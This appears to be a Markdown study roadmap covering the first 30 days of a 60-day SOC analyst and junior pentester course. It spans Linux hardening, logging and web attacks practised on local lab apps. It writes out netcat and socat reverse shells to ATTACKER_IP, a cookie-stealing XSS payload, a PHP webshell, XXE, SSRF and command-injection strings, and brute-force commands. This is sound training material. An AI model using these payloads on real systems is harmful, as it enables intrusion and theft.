# 🛡️ 60-Day Job-Ready Cybersecurity Roadmap
### SOC Analyst & Junior Pentester Track — 2026 Edition
> **Platform:** Arch Linux | **Hardware:** Lenovo LOQ (i5-13500H, 16GB RAM, RTX 4050)
> **Daily Baseline:** 2 hours | **Deep Dive:** +1–2 hours when energy allows
> **Free Platforms Only:** TryHackMe · PortSwigger · OverTheWire · PicoCTF · HTB Free

---

## 📐 How to Use This Roadmap

- `[ ]` = Task to complete. Check it off in GitHub by editing the README.
- **🔵 Baseline** = Core 2-hour task. Non-negotiable.
- **🟠 Deep Dive** = Optional extension for high-energy days.
- **🟣 AI Assist** = Use an LLM (Claude, Gemini, etc.) for this specific task.
- **📝 Portfolio Sunday** = Every Sunday, publish a write-up to GitHub/a blog.
- Each Pillar ends with a **Capstone Project** that goes directly on your CV.

---

## 🗓️ Master Schedule Overview

| Days | Pillar | Focus |
|------|--------|-------|
| 1–15 | Pillar 1 | System Internals, Linux Hardening & Networking |
| 16–30 | Pillar 2 | Web & API Security (OWASP Top 10 + JWT/OAuth) |
| 31–45 | Pillar 3 | Defensive SOC Mindset (SIEM, IDS, Threat Hunting) |
| 46–60 | Pillar 4 | Scripting, GPU Cracking & Enterprise AD |

---

---

# 🔵 PILLAR 1 — System Internals & Networking
## Days 1–15

> **Goal:** Transform your Arch Linux install from a workstation into a hardened, auditable security lab. Understand what "normal" looks like so you can detect "abnormal."

---

### ✅ Day 1 — Lab Bootstrap & Security Baseline

**🔵 Baseline (2 hrs)**
- [ ] Install core security tools from AUR/official repos:
  ```bash
  sudo pacman -S wireshark-qt nmap netcat openbsd-netcat tcpdump git base-devel
  yay -S lynis burpsuite-community-bin metasploit john hashcat
  ```
- [ ] Run your **first Lynis audit** — this is your security baseline:
  ```bash
  sudo lynis audit system | tee ~/security-audit/lynis-day1.txt
  ```
- [ ] Record your initial Lynis hardening index score in your notes.
- [ ] Add your user to the `wireshark` group (Arch-specific step):
  ```bash
  sudo usermod -aG wireshark $USER && newgrp wireshark
  ```
- [ ] Enable and start essential logging:
  ```bash
  sudo systemctl enable --now systemd-journald auditd
  ```

**🟠 Deep Dive**
- [ ] Read the full Lynis output. For every `[WARNING]`, research what it means and why it's a risk.
- [ ] Install `auditd` and write your first audit rule to watch `/etc/passwd`:
  ```bash
  sudo auditctl -w /etc/passwd -p rwxa -k passwd_watch
  ```

**🟣 AI Assist**
- [ ] Copy one Lynis warning into an LLM and ask: *"Explain this Lynis warning, its CVSS risk level, and the exact Arch Linux command to remediate it."*

---

### ✅ Day 2 — The Linux Filesystem as an Attacker's Map

**🔵 Baseline (2 hrs)**
- [ ] Master SUID/SGID hunting — a core privesc technique:
  ```bash
  find / -perm -4000 -type f 2>/dev/null | tee ~/suid-binaries.txt
  find / -perm -2000 -type f 2>/dev/null | tee ~/sgid-binaries.txt
  ```
- [ ] Compare your SUID list against GTFOBins (`https://gtfobins.github.io/`) — identify which of YOUR system's binaries can be abused.
- [ ] Understand the `/proc` filesystem as a live attack surface:
  ```bash
  cat /proc/self/maps        # memory map of current process
  ls -la /proc/$$/fd         # open file descriptors
  cat /proc/net/tcp          # active connections (raw hex)
  ```
- [ ] Write a one-liner to decode the hex IPs from `/proc/net/tcp` to dotted notation. Research how to do it.

**🟠 Deep Dive**
- [ ] Complete OverTheWire: **Bandit** Levels 0–10 (`https://overthewire.org/wargames/bandit/`)
- [ ] For each level, document the command used and the concept it teaches.

**🟣 AI Assist**
- [ ] Paste your SUID output to an LLM: *"Which of these SUID binaries are exploitable according to GTFOBins? Give me the exact exploit command for each."*

---

### ✅ Day 3 — journalctl: The SOC Analyst's First Tool

**🔵 Baseline (2 hrs)**
- [ ] Learn the essential `journalctl` incantations every SOC analyst must know:
  ```bash
  # Real-time monitoring (like tail -f but for all system events)
  journalctl -f

  # Filter by time window (critical for incident response)
  journalctl --since "2024-01-01 09:00:00" --until "2024-01-01 18:00:00"

  # Find all authentication failures
  journalctl _SYSTEMD_UNIT=sshd.service | grep "Failed"

  # Filter by priority (0=emerg to 7=debug)
  journalctl -p 3 -xb   # errors from current boot

  # Output as JSON for SIEM ingestion
  journalctl -o json-pretty | head -50
  ```
- [ ] Intentionally trigger failed SSH logins (`ssh wronguser@localhost`) and then find them in the journal.
- [ ] Write a Bash one-liner that extracts all unique IPs that failed SSH authentication in the last 24 hours.

**🟠 Deep Dive**
- [ ] Set up `fail2ban` from the AUR and configure it to ban IPs after 3 failed SSH attempts:
  ```bash
  yay -S fail2ban
  sudo systemctl enable --now fail2ban
  ```
- [ ] Configure `/etc/fail2ban/jail.local` with a custom SSH jail.
- [ ] Verify it works, then find the ban entry in `journalctl`.

---

### ✅ Day 4 — Docker: Isolated Labs Without a Second Machine

**🔵 Baseline (2 hrs)**
- [ ] Install Docker on Arch and configure it properly:
  ```bash
  sudo pacman -S docker docker-compose
  sudo systemctl enable --now docker
  sudo usermod -aG docker $USER
  ```
- [ ] Pull and run your first vulnerable target (DVWA):
  ```bash
  docker pull vulnerables/web-dvwa
  docker run -d -p 80:80 vulnerables/web-dvwa
  ```
- [ ] Access DVWA at `http://localhost` — log in with `admin/password`.
- [ ] Understand Docker networking from a security perspective:
  ```bash
  docker network ls
  docker network inspect bridge
  ip addr show docker0   # see the virtual bridge interface on your host
  ```
- [ ] Pull and run **Juice Shop** (OWASP's modern vulnerable app):
  ```bash
  docker run -d -p 3000:3000 bkimminich/juice-shop
  ```

**🟠 Deep Dive**
- [ ] Build a custom `docker-compose.yml` that runs DVWA + Juice Shop + a Kali sidecar container on an isolated internal network named `pentest-lab`.
- [ ] Research Docker escape techniques — understand why you should never run containers as root in production.

---

### ✅ Day 5 — Wireshark: Seeing the Wire (Day 1 of 2)

**🔵 Baseline (2 hrs)**
- [ ] Capture traffic on your loopback interface while accessing DVWA:
  ```bash
  # Or use the Wireshark GUI — capture on 'lo' interface
  sudo tcpdump -i lo -w ~/captures/dvwa-session.pcap
  ```
- [ ] Open the pcap in Wireshark. Master these display filters:
  ```
  http                          # all HTTP traffic
  http.request.method == "POST" # capture login forms
  tcp.flags.syn == 1            # TCP handshake initiation
  ip.addr == 172.17.0.2         # filter by Docker container IP
  frame contains "password"     # keyword search in packets
  ```
- [ ] Log into DVWA and capture your own plaintext password in Wireshark. This is why HTTPS matters.
- [ ] Use "Follow TCP Stream" to reconstruct a complete HTTP session.

**🟠 Deep Dive**
- [ ] Install `tshark` (CLI Wireshark) and write a command to extract all HTTP POST bodies from a pcap:
  ```bash
  tshark -r dvwa-session.pcap -Y "http.request.method==POST" -T fields -e http.file_data
  ```

**📝 Portfolio Sunday (if Day 5 is a Sunday)**
> Write a GitHub post: *"What I Saw on My Own Network: A Beginner's Wireshark Lab"*

---

### ✅ Day 6 — Wireshark: Protocol Deep Dive (Day 2 of 2)

**🔵 Baseline (2 hrs)**
- [ ] Download the Wireshark sample captures: `https://wiki.wireshark.org/SampleCaptures`
- [ ] Analyze `http.pcap` — reconstruct the full browsing session.
- [ ] Analyze `dns.pcap` — understand DNS query/response structure. Why is DNS a C2 channel?
- [ ] Analyze `arp-storm.pcap` — identify what an ARP flood looks like on the wire.
- [ ] Learn to identify a **TCP port scan** pattern (SYN with no ACK responses).
- [ ] Run `nmap -sS localhost` against yourself and capture it — identify the scan in Wireshark.

**🟠 Deep Dive**
- [ ] Complete TryHackMe Room: **Wireshark: The Basics** (Free)
- [ ] Write a `tshark` command to extract all DNS queries from a pcap and sort by frequency — simulating DNS exfiltration detection.

---

### ✅ Day 7 — 📝 Portfolio Sunday #1

**🔵 Baseline (2 hrs)**
- [ ] **GitHub Write-up:** Create a repo named `cybersec-journey`. Write `Week1-Linux-Hardening.md`:
  - Your before/after Lynis score
  - Top 3 vulnerabilities you found and fixed on your own system
  - A screenshot of your plaintext password captured in Wireshark
  - Your SUID binary analysis and any GTFOBins matches
- [ ] **Harden One Thing:** Apply 3 Lynis recommendations from Day 1. Re-run Lynis and document the score improvement.
- [ ] **Reflection:** Add a `TIL.md` (Today I Learned) file to your repo. Start logging daily learnings.

**🟠 Deep Dive**
- [ ] Register on TryHackMe and complete the **Pre-Security** learning path fundamentals.
- [ ] Start OverTheWire Bandit — aim for Level 15 by end of Week 2.

---

### ✅ Day 8 — nmap: The Network Mapper (Professional Usage)

**🔵 Baseline (2 hrs)**
- [ ] Run a full professional-grade scan against your Docker lab:
  ```bash
  # Host discovery
  nmap -sn 172.17.0.0/24

  # SYN scan + service version + OS detection + default scripts
  sudo nmap -sS -sV -O -sC -p- 172.17.0.2 -oA ~/scans/dvwa-full

  # Vulnerability scanning with NSE scripts
  sudo nmap --script vuln 172.17.0.2 -oN ~/scans/dvwa-vuln.txt
  ```
- [ ] Open the XML output in a browser or parse it:
  ```bash
  cat ~/scans/dvwa-full.xml | grep -E "port|service|state"
  ```
- [ ] Understand the three output formats: `-oN` (normal), `-oX` (XML), `-oG` (grepable).
- [ ] Research why SYN scan (`-sS`) requires root and how it differs from connect scan (`-sT`).

**🟠 Deep Dive**
- [ ] Write a Bash script that takes a CIDR range, runs an nmap scan, and emails/saves a report if any new ports open compared to a baseline scan.

**🟣 AI Assist**
- [ ] Paste your nmap output to an LLM: *"Analyze this nmap scan output. For each open port and service version, identify known CVEs from 2023–2025 and their CVSS scores."*

---

### ✅ Day 9 — Netcat & Socat: The Attacker's Swiss Army Knife

**🔵 Baseline (2 hrs)**
- [ ] Master the 10 Netcat commands every security professional uses:
  ```bash
  # Simple port listener
  nc -lvnp 4444

  # Connect to a port
  nc -nv 172.17.0.2 80

  # Banner grabbing
  echo "" | nc -nv -w1 172.17.0.2 22

  # File transfer (receiver)
  nc -lvnp 9001 > received_file.txt
  # File transfer (sender)
  nc -nv 172.17.0.2 9001 < file_to_send.txt

  # Bind shell (on target — dangerous, lab only)
  nc -lvnp 4444 -e /bin/bash

  # Reverse shell (on attacker, target connects back)
  nc -lvnp 4444  # attacker listens
  nc -nv ATTACKER_IP 4444 -e /bin/bash  # target connects
  ```
- [ ] Set up a reverse shell between two Docker containers. Capture the session in Wireshark. What does a reverse shell look like on the wire?
- [ ] Install and use `socat` for an encrypted reverse shell:
  ```bash
  # Generate a self-signed cert
  openssl req -newkey rsa:2048 -nodes -keyout shell.key -x509 -days 362 -out shell.crt
  cat shell.key shell.crt > shell.pem

  # Listener (attacker)
  socat OPENSSL-LISTEN:443,cert=shell.pem,verify=0 FILE:`tty`,raw,echo=0

  # Connect (target)
  socat OPENSSL:ATTACKER_IP:443,verify=0 EXEC:/bin/bash,pty,stderr,setsid,sigint,sane
  ```
- [ ] Try to detect the encrypted socat shell in Wireshark. Compare to the plaintext nc shell.

---

### ✅ Day 10 — firewalld & iptables: Building Your Defensive Perimeter

**🔵 Baseline (2 hrs)**
- [ ] Understand the relationship between firewalld, nftables, and iptables on Arch.
- [ ] Install and configure `firewalld`:
  ```bash
  sudo pacman -S firewalld
  sudo systemctl enable --now firewalld
  ```
- [ ] Implement a default-deny policy with specific allows:
  ```bash
  # Set default zone to drop
  sudo firewall-cmd --set-default-zone=drop

  # Allow only what's needed
  sudo firewall-cmd --permanent --add-service=ssh
  sudo firewall-cmd --permanent --add-port=8080/tcp  # for your lab
  sudo firewall-cmd --reload
  ```
- [ ] Write `iptables` rules directly to log and drop port scans:
  ```bash
  # Log and drop SYN scans
  sudo iptables -I INPUT -p tcp --tcp-flags ALL SYN -m limit --limit 1/s -j LOG --log-prefix "SYN_SCAN: "
  sudo iptables -I INPUT -p tcp --tcp-flags ALL SYN -m limit --limit 1/s --limit-burst 3 -j DROP
  ```
- [ ] Verify by running `nmap -sS localhost` and checking `journalctl` for your `SYN_SCAN` log entries.

---

### ✅ Day 11 — SSH Security: Hardening & Attack Detection

**🔵 Baseline (2 hrs)**
- [ ] Harden `/etc/ssh/sshd_config` using security best practices:
  ```bash
  # Add these to /etc/ssh/sshd_config
  PermitRootLogin no
  PasswordAuthentication no
  PubkeyAuthentication yes
  MaxAuthTries 3
  LoginGraceTime 20
  AllowUsers yourusername
  Protocol 2
  X11Forwarding no
  AllowAgentForwarding no
  ClientAliveInterval 300
  ClientAliveCountMax 2
  ```
- [ ] Generate an Ed25519 key pair (more secure than RSA-2048):
  ```bash
  ssh-keygen -t ed25519 -C "your_email@example.com" -f ~/.ssh/id_ed25519
  ```
- [ ] Set up a local SSH server in Docker and practice key-based auth.
- [ ] Simulate a brute-force attack using `hydra` against your Docker SSH container:
  ```bash
  yay -S hydra
  hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://172.17.0.2
  ```
- [ ] Find the brute-force attempt in `journalctl` — write the exact filter command.

**🟠 Deep Dive**
- [ ] Configure `sshd` to log at verbose level and identify the exact log lines that indicate a brute force vs. a single wrong password.
- [ ] Set up `Port Knocking` using `knockd` from AUR as an additional layer.

---

### ✅ Day 12 — Auditd: Enterprise-Grade Linux Logging

**🔵 Baseline (2 hrs)**
- [ ] Install and configure `auditd` for SOC-grade logging:
  ```bash
  sudo pacman -S audit
  sudo systemctl enable --now auditd
  ```
- [ ] Write a professional audit ruleset at `/etc/audit/rules.d/99-security.rules`:
  ```bash
  # Track identity changes
  -w /etc/passwd -p wa -k identity
  -w /etc/shadow -p wa -k identity
  -w /etc/group -p wa -k identity
  -w /etc/sudoers -p wa -k sudoers_change

  # Track privilege escalation
  -a always,exit -F arch=b64 -S setuid -k privilege_escalation
  -a always,exit -F arch=b64 -S ptrace -k privilege_escalation

  # Track file deletion
  -a always,exit -F arch=b64 -S unlinkat -k file_deletion

  # Track outbound network connections
  -a always,exit -F arch=b64 -S connect -k outbound_connection

  # Track execution of suspicious tools
  -w /usr/bin/nmap -p x -k recon_tool
  -w /usr/bin/tcpdump -p x -k recon_tool
  ```
- [ ] Use `ausearch` and `aureport` to query audit logs:
  ```bash
  ausearch -k identity --start recent
  aureport --login --summary
  aureport --executable --summary
  ```
- [ ] Run `nmap` and then find the exact audit log entry for it.

**🟣 AI Assist**
- [ ] Paste 20 lines of `auditd` output to an LLM: *"Analyze these auditd log entries and identify any indicators of compromise (IOCs). Map each finding to a MITRE ATT&CK technique."*

---

### ✅ Day 13 — Cryptography in Practice

**🔵 Baseline (2 hrs)**
- [ ] Use `openssl` as a learning tool for understanding encryption:
  ```bash
  # Generate RSA key pair
  openssl genrsa -out private.pem 2048
  openssl rsa -in private.pem -pubout -out public.pem

  # Encrypt and decrypt a file
  echo "Secret message" > secret.txt
  openssl rsautl -encrypt -pubin -inkey public.pem -in secret.txt -out secret.enc
  openssl rsautl -decrypt -inkey private.pem -in secret.enc

  # Hash a file (multiple algorithms)
  openssl dgst -sha256 secret.txt
  openssl dgst -md5 secret.txt

  # Inspect a TLS certificate
  openssl s_client -connect google.com:443 | openssl x509 -text -noout
  ```
- [ ] Complete PicoCTF **Cryptography** category challenges — aim for 3–5 challenges.
- [ ] Understand the difference between symmetric (AES) and asymmetric (RSA) encryption with a practical demonstration.

**🟠 Deep Dive**
- [ ] Install and use `GnuPG` for email-style encryption:
  ```bash
  gpg --full-generate-key
  gpg --export --armor your@email.com > mypubkey.asc
  ```
- [ ] Research how TLS 1.3 differs from TLS 1.2 and why it matters for security.

---

### ✅ Day 14 — Pillar 1 Capstone: Automated Security Audit Script

**🔵 Baseline (2 hrs)**
- [ ] Write a Bash script `system_audit.sh` that automates your entire Pillar 1 workflow:
  ```bash
  #!/bin/bash
  # ============================================
  # System Security Audit Script
  # Author: [Your Name] | Date: $(date)
  # ============================================

  REPORT_DIR="$HOME/audit-reports/$(date +%Y%m%d)"
  mkdir -p "$REPORT_DIR"

  echo "[*] Starting Security Audit..."

  # 1. Lynis Audit
  echo "[*] Running Lynis..."
  sudo lynis audit system --quiet > "$REPORT_DIR/lynis.txt"
  LYNIS_SCORE=$(grep "Hardening index" "$REPORT_DIR/lynis.txt" | awk '{print $NF}')
  echo "[+] Lynis Score: $LYNIS_SCORE"

  # 2. SUID Binary Hunt
  echo "[*] Hunting SUID binaries..."
  find / -perm -4000 -type f 2>/dev/null > "$REPORT_DIR/suid.txt"
  echo "[+] Found $(wc -l < "$REPORT_DIR/suid.txt") SUID binaries"

  # 3. Listening Services
  echo "[*] Checking listening services..."
  ss -tlnp > "$REPORT_DIR/listening_ports.txt"

  # 4. Failed Auth Attempts (last 24h)
  echo "[*] Extracting failed auth attempts..."
  journalctl --since "24 hours ago" | grep "Failed password" > "$REPORT_DIR/failed_auth.txt"
  echo "[+] Found $(wc -l < "$REPORT_DIR/failed_auth.txt") failed auth attempts"

  # 5. World-Writable Files
  echo "[*] Finding world-writable files..."
  find /etc /usr /bin /sbin -perm -002 -type f 2>/dev/null > "$REPORT_DIR/world_writable.txt"

  # 6. Recent sudoers changes (auditd)
  echo "[*] Checking sudoers modifications..."
  ausearch -k sudoers_change --start "24 hours ago" > "$REPORT_DIR/sudoers_changes.txt" 2>/dev/null

  echo "[+] Audit complete. Report saved to: $REPORT_DIR"
  echo "[+] Summary:"
  echo "    - Lynis Score: $LYNIS_SCORE"
  echo "    - SUID Binaries: $(wc -l < "$REPORT_DIR/suid.txt")"
  echo "    - Failed Auth: $(wc -l < "$REPORT_DIR/failed_auth.txt")"
  ```
- [ ] Make it executable and run it: `chmod +x system_audit.sh && ./system_audit.sh`
- [ ] Set it up as a daily cron job: `crontab -e` → `0 7 * * * /home/user/system_audit.sh`

**🟣 AI Assist**
- [ ] Paste your script to an LLM: *"Review this Bash security audit script for bugs, security anti-patterns, and missing checks. Suggest 5 improvements with code."*

---

### ✅ Day 15 — 📝 Portfolio Sunday #2 + Pillar 1 Review

**🔵 Baseline (2 hrs)**
- [ ] **GitHub Write-up:** `Week2-Networking-Wireshark.md`
  - Document your reverse shell lab with Wireshark screenshots
  - Your SSH hardening checklist (before/after `sshd_config`)
  - The audit script source code with explanation
  - Your Lynis score progression (Day 1 → Day 14)
- [ ] **Self-Assessment:** Can you answer these without looking it up?
  - [ ] What is the difference between a bind shell and a reverse shell?
  - [ ] Name 3 SUID binaries exploitable via GTFOBins.
  - [ ] What `journalctl` command finds all critical errors from the last boot?
  - [ ] What does a SYN scan look like in Wireshark vs a full connect scan?
- [ ] **TryHackMe:** Complete the **"Linux Fundamentals"** path if not done.

---
---

# 🔴 PILLAR 2 — Modern Web & API Security
## Days 16–30

> **Goal:** Think like a web attacker. Master OWASP Top 10, then go beyond into modern API vulnerabilities. Every attack you learn, you will later defend against in Pillar 3.

---

### ✅ Day 16 — Web Fundamentals for Attackers

**🔵 Baseline (2 hrs)**
- [ ] Set up Burp Suite Community Edition (already installed via AUR):
  - [ ] Configure Firefox to proxy through `127.0.0.1:8080`
  - [ ] Install Burp's CA certificate in Firefox
  - [ ] Intercept your first request to Juice Shop
- [ ] Master the Burp Suite workflow:
  - [ ] **Intercept** a login request → modify the username field → forward
  - [ ] Use the **Repeater** to replay and modify requests manually
  - [ ] Use **Decoder** to Base64-encode/decode and URL-encode strings
- [ ] Understand HTTP request anatomy at the attacker level:
  ```
  POST /login HTTP/1.1
  Host: localhost:3000
  Content-Type: application/json
  Cookie: session=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...

  {"email":"admin@juice-sh.op","password":"admin123"}
  ```
- [ ] Start PortSwigger Academy: **"Web Security Academy — Learning Path"** (`https://portswigger.net/web-security`)

---

### ✅ Day 17 — SQL Injection: Theory to Exploitation

**🔵 Baseline (2 hrs)**
- [ ] Complete PortSwigger Labs: **SQL Injection** (all Apprentice-level labs)
- [ ] Practice on DVWA at SQL Injection (Low, Medium, and High difficulty):
  - [ ] **Low:** Manual `' OR '1'='1` injection
  - [ ] **Medium:** Bypass numeric parameter filtering
  - [ ] **High:** Bypass the session-based protection
- [ ] Use `sqlmap` from AUR for automated detection (understand what it does, don't just run it blindly):
  ```bash
  yay -S sqlmap
  # Capture the vulnerable request in Burp → save to request.txt
  sqlmap -r request.txt --dbs --batch
  sqlmap -r request.txt -D dvwa --tables --batch
  sqlmap -r request.txt -D dvwa -T users --dump --batch
  ```
- [ ] Understand **Blind SQLi** (Boolean-based and Time-based) — these are harder and more common.

**🟠 Deep Dive**
- [ ] Complete PortSwigger Labs: **SQL Injection** Practitioner-level labs
- [ ] Set up a vulnerable PostgreSQL container and practice PostgreSQL-specific injection syntax.

---

### ✅ Day 18 — XSS: Cross-Site Scripting in Depth

**🔵 Baseline (2 hrs)**
- [ ] Complete PortSwigger Labs: **Cross-Site Scripting** (Apprentice + Practitioner)
- [ ] Understand the three types of XSS with examples:
  - **Reflected XSS:** Payload is in the URL, affects one victim
  - **Stored XSS:** Payload is in the database, affects all visitors
  - **DOM-based XSS:** Payload is processed by JavaScript on the client
- [ ] Practice all three types on DVWA.
- [ ] Write a stored XSS payload that steals cookies:
  ```javascript
  <script>
  var img = new Image();
  img.src = 'http://YOUR_IP:8000/steal?cookie=' + document.cookie;
  </script>
  ```
- [ ] Set up a Python HTTP server to receive stolen cookies: `python3 -m http.server 8000`
- [ ] Capture the stolen session cookie in your terminal and use it in Burp to hijack the session.

**🟣 AI Assist**
- [ ] Ask an LLM: *"Give me 10 XSS payloads that bypass common WAF filters, explain each bypass technique, and show me the secure code fix using Content Security Policy headers."*

---

### ✅ Day 19 — Authentication & Session Management Attacks

**🔵 Baseline (2 hrs)**
- [ ] Complete PortSwigger Labs: **Authentication** vulnerabilities (Apprentice)
- [ ] Practice on Juice Shop:
  - [ ] Bypass login using SQL injection
  - [ ] Find and exploit the "Forgotten Password" weakness
  - [ ] Perform a credential stuffing attack using Burp Intruder
- [ ] Understand **session fixation** vs **session hijacking**
- [ ] Use Burp Intruder to brute-force a login form:
  - [ ] Set the password field as the payload position
  - [ ] Use the `best1050.txt` wordlist
  - [ ] Identify successful login via response length difference

**🟠 Deep Dive**
- [ ] Complete PortSwigger Labs: **Authentication** Practitioner level
- [ ] Research **Multi-Factor Authentication (MFA) bypass** techniques: SIM swapping, OTP brute force, MFA fatigue attacks.

---

### ✅ Day 20 — IDOR, Access Control & Path Traversal

**🔵 Baseline (2 hrs)**
- [ ] Complete PortSwigger Labs: **Access Control Vulnerabilities** (Apprentice + Practitioner)
- [ ] Complete PortSwigger Labs: **Path Traversal** (all levels)
- [ ] Practice IDOR on Juice Shop:
  - [ ] Access another user's basket by manipulating the `basketId` parameter
  - [ ] Change another user's delivery address
- [ ] Test for path traversal manually:
  ```
  GET /download?file=../../../../etc/passwd HTTP/1.1
  GET /download?file=..%2F..%2F..%2Fetc%2Fpasswd HTTP/1.1
  GET /download?file=....//....//....//etc/passwd HTTP/1.1
  ```
- [ ] Use Burp's **Param Miner** extension to discover hidden parameters.

---

### ✅ Day 21 — 📝 Portfolio Sunday #3

**🔵 Baseline (2 hrs)**
- [ ] **GitHub Write-up:** `Pillar2-Week1-SQLi-XSS.md`
  - Screenshot of your successful SQLi dump from DVWA
  - Your cookie stealer XSS payload with proof of the stolen session
  - Write-up of one PortSwigger lab solution (explain your thought process)
  - Payloads that worked, payloads that didn't, and why
- [ ] **Practice:** OverTheWire **Natas** — Levels 0–5 (web security wargame)

---

### ✅ Day 22 — File Upload & XXE Vulnerabilities

**🔵 Baseline (2 hrs)**
- [ ] Complete PortSwigger Labs: **File Upload Vulnerabilities** (Apprentice + Practitioner)
- [ ] Practice on DVWA — File Upload at Low/Medium/High:
  - [ ] **Low:** Upload a PHP webshell directly
    ```php
    <?php system($_GET['cmd']); ?>
    ```
  - [ ] **Medium:** Bypass MIME type check using Burp (change Content-Type header)
  - [ ] **High:** Bypass using double extension (`.php.jpg`) or null byte
- [ ] Complete PortSwigger Labs: **XXE Injection** (Apprentice)
- [ ] Test XXE to read local files:
  ```xml
  <?xml version="1.0" encoding="UTF-8"?>
  <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
  <data><item>&xxe;</item></data>
  ```

**🟠 Deep Dive**
- [ ] Research **Blind XXE** using out-of-band (OOB) data exfiltration.
- [ ] Understand how XXE can lead to SSRF (Server-Side Request Forgery).

---

### ✅ Day 23 — SSRF & Command Injection

**🔵 Baseline (2 hrs)**
- [ ] Complete PortSwigger Labs: **Server-Side Request Forgery (SSRF)** (Apprentice + Practitioner)
- [ ] Understand why SSRF is critical in cloud environments (AWS IMDSv1 credential theft):
  ```
  # Classic AWS SSRF payload
  http://169.254.169.254/latest/meta-data/iam/security-credentials/
  ```
- [ ] Complete PortSwigger Labs: **OS Command Injection** (Apprentice)
- [ ] Practice command injection on DVWA:
  ```
  127.0.0.1; id
  127.0.0.1 && cat /etc/passwd
  127.0.0.1 | whoami
  127.0.0.1; ls -la /
  ```
- [ ] Chain a command injection to get a reverse shell back to Netcat.

---

### ✅ Day 24 — 🔑 API Security: JWT Attacks

> This is a high-demand skill in 2026. APIs are everywhere, and JWT is their most common auth mechanism.

**🔵 Baseline (2 hrs)**
- [ ] Understand JWT structure: `header.payload.signature` — decode one at `https://jwt.io`:
  ```
  # Decode the JWT you grabbed from Juice Shop login
  eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6MSwiZW1haWwiOiJhZG1pbkBqdWljZS1zaC5vcCIsImlhdCI6MTY...
  ```
- [ ] Complete PortSwigger Labs: **JWT Attacks** (ALL levels — this is critical)
- [ ] Practice the four key JWT attacks:
  1. **None Algorithm Attack:** Change `"alg": "HS256"` to `"alg": "none"` and remove the signature
  2. **Algorithm Confusion (RS256→HS256):** Trick the server into verifying with the public key as an HMAC secret
  3. **Weak Secret Brute Force:**
     ```bash
     # Install jwt-cracker from AUR
     yay -S hashcat
     # Use hashcat mode 16500 for JWT:
     hashcat -a 0 -m 16500 <jwt_token> /usr/share/wordlists/rockyou.txt
     ```
  4. **Kid Header Injection:** Path traversal in the `kid` claim to use a null byte as the signing key

**🟣 AI Assist**
- [ ] Ask an LLM: *"Explain the RS256 to HS256 algorithm confusion attack step by step. What is the exact mathematical reason it works? How does a developer fix it?"*

---

### ✅ Day 25 — 🔑 API Security: OAuth 2.0 Bypass & REST API Testing

**🔵 Baseline (2 hrs)**
- [ ] Complete PortSwigger Labs: **OAuth Authentication** (Apprentice + Practitioner)
- [ ] Understand the OAuth 2.0 flow and where it breaks:
  - `redirect_uri` manipulation
  - `state` parameter CSRF bypass
  - Authorization code interception
  - Open redirect chaining
- [ ] Set up a REST API testing environment using the Juice Shop API:
  ```bash
  # Explore the Juice Shop API endpoints
  curl -s http://localhost:3000/api/Users/ | python3 -m json.tool
  curl -s http://localhost:3000/ftp/  # directory listing
  ```
- [ ] Use Burp Suite to test the Juice Shop API for:
  - [ ] Broken Object Level Authorization (BOLA/IDOR)
  - [ ] Mass Assignment vulnerabilities
  - [ ] Missing rate limiting on sensitive endpoints

**🟠 Deep Dive**
- [ ] Install and use `ffuf` for API endpoint fuzzing:
  ```bash
  yay -S ffuf
  ffuf -u http://localhost:3000/api/FUZZ -w /usr/share/wordlists/api-endpoints.txt -mc 200,201,401
  ```
- [ ] Research **GraphQL security** — introspection queries, depth attacks, and batch attacks.

---

### ✅ Day 26 — Broken Access Control & Security Misconfiguration

**🔵 Baseline (2 hrs)**
- [ ] Complete PortSwigger Labs: **Clickjacking** and **CORS** vulnerabilities
- [ ] Test for CORS misconfiguration manually:
  ```bash
  curl -H "Origin: https://evil.com" -I http://localhost:3000/api/Users/
  # Check response for: Access-Control-Allow-Origin: https://evil.com
  ```
- [ ] Research **HTTP Security Headers** and test any website:
  ```bash
  curl -I https://example.com | grep -i "content-security-policy\|x-frame-options\|strict-transport"
  ```
- [ ] Use `nikto` for automated web server misconfiguration scanning:
  ```bash
  yay -S nikto
  nikto -h http://localhost:80 -o nikto-report.html -Format html
  ```
- [ ] Complete 3 Juice Shop challenges from the "Security Misconfiguration" category.

---

### ✅ Day 27 — Burp Suite Professional Workflow

**🔵 Baseline (2 hrs)**
- [ ] Master **Burp Intruder** attack types:
  - **Sniper:** Single payload position (brute-force passwords)
  - **Battering Ram:** Same payload in all positions (credential stuffing)
  - **Pitchfork:** Paired payloads (username list + password list, same index)
  - **Cluster Bomb:** All combinations (full brute force — be careful)
- [ ] Use the **Burp Scanner** (Community version) on DVWA.
- [ ] Master **Burp Collaborator** concepts (even in Community, understand OOB testing).
- [ ] Write a Burp **Match and Replace rule** to automatically inject your test header into all requests:
  ```
  X-Forwarded-For: 127.0.0.1
  ```
- [ ] Practice using **Burp Turbo Intruder** extension for high-speed attacks.

---

### ✅ Day 28 — 📝 Portfolio Sunday #4 + API CTF

**🔵 Baseline (2 hrs)**
- [ ] **GitHub Write-up:** `Pillar2-API-Security-JWT-OAuth.md`
  - Explain the JWT "none algorithm" attack with code and screenshots
  - Document your OAuth bypass lab solution
  - Include your CORS test results
  - Write a "Developer Fix" section for each vulnerability
- [ ] **CTF Practice:** PicoCTF — **Web Exploitation** category — complete 5 challenges
- [ ] **OverTheWire Natas:** Continue to Level 15+

---

### ✅ Day 29 — Full Web Pentest Simulation (DVWA Low → High)

**🔵 Baseline (2 hrs)**
- [ ] Reset DVWA to **Low** difficulty. Set a 2-hour timer. Attempt to:
  - [ ] Get SQLi database dump
  - [ ] Upload and execute a PHP webshell
  - [ ] Steal an admin cookie via XSS
  - [ ] Get a reverse shell via Command Injection
  - [ ] Exploit CSRF to change admin password
- [ ] Document every step as a **pentest report** — this format is what employers want:
  ```markdown
  ## Finding: SQL Injection in Login Form
  **Severity:** Critical (CVSS 9.8)
  **URL:** http://dvwa.local/login.php
  **Parameter:** username
  **Payload:** ' OR '1'='1'--
  **Impact:** Full database compromise, authentication bypass
  **Evidence:** [screenshot]
  **Remediation:** Use parameterized queries. Example: ...
  ```

---

### ✅ Day 30 — Pillar 2 Capstone: Full Bug Report

**🔵 Baseline (2 hrs)**
- [ ] Write a complete, professional **Penetration Testing Report** for DVWA or Juice Shop.
- [ ] The report must include:
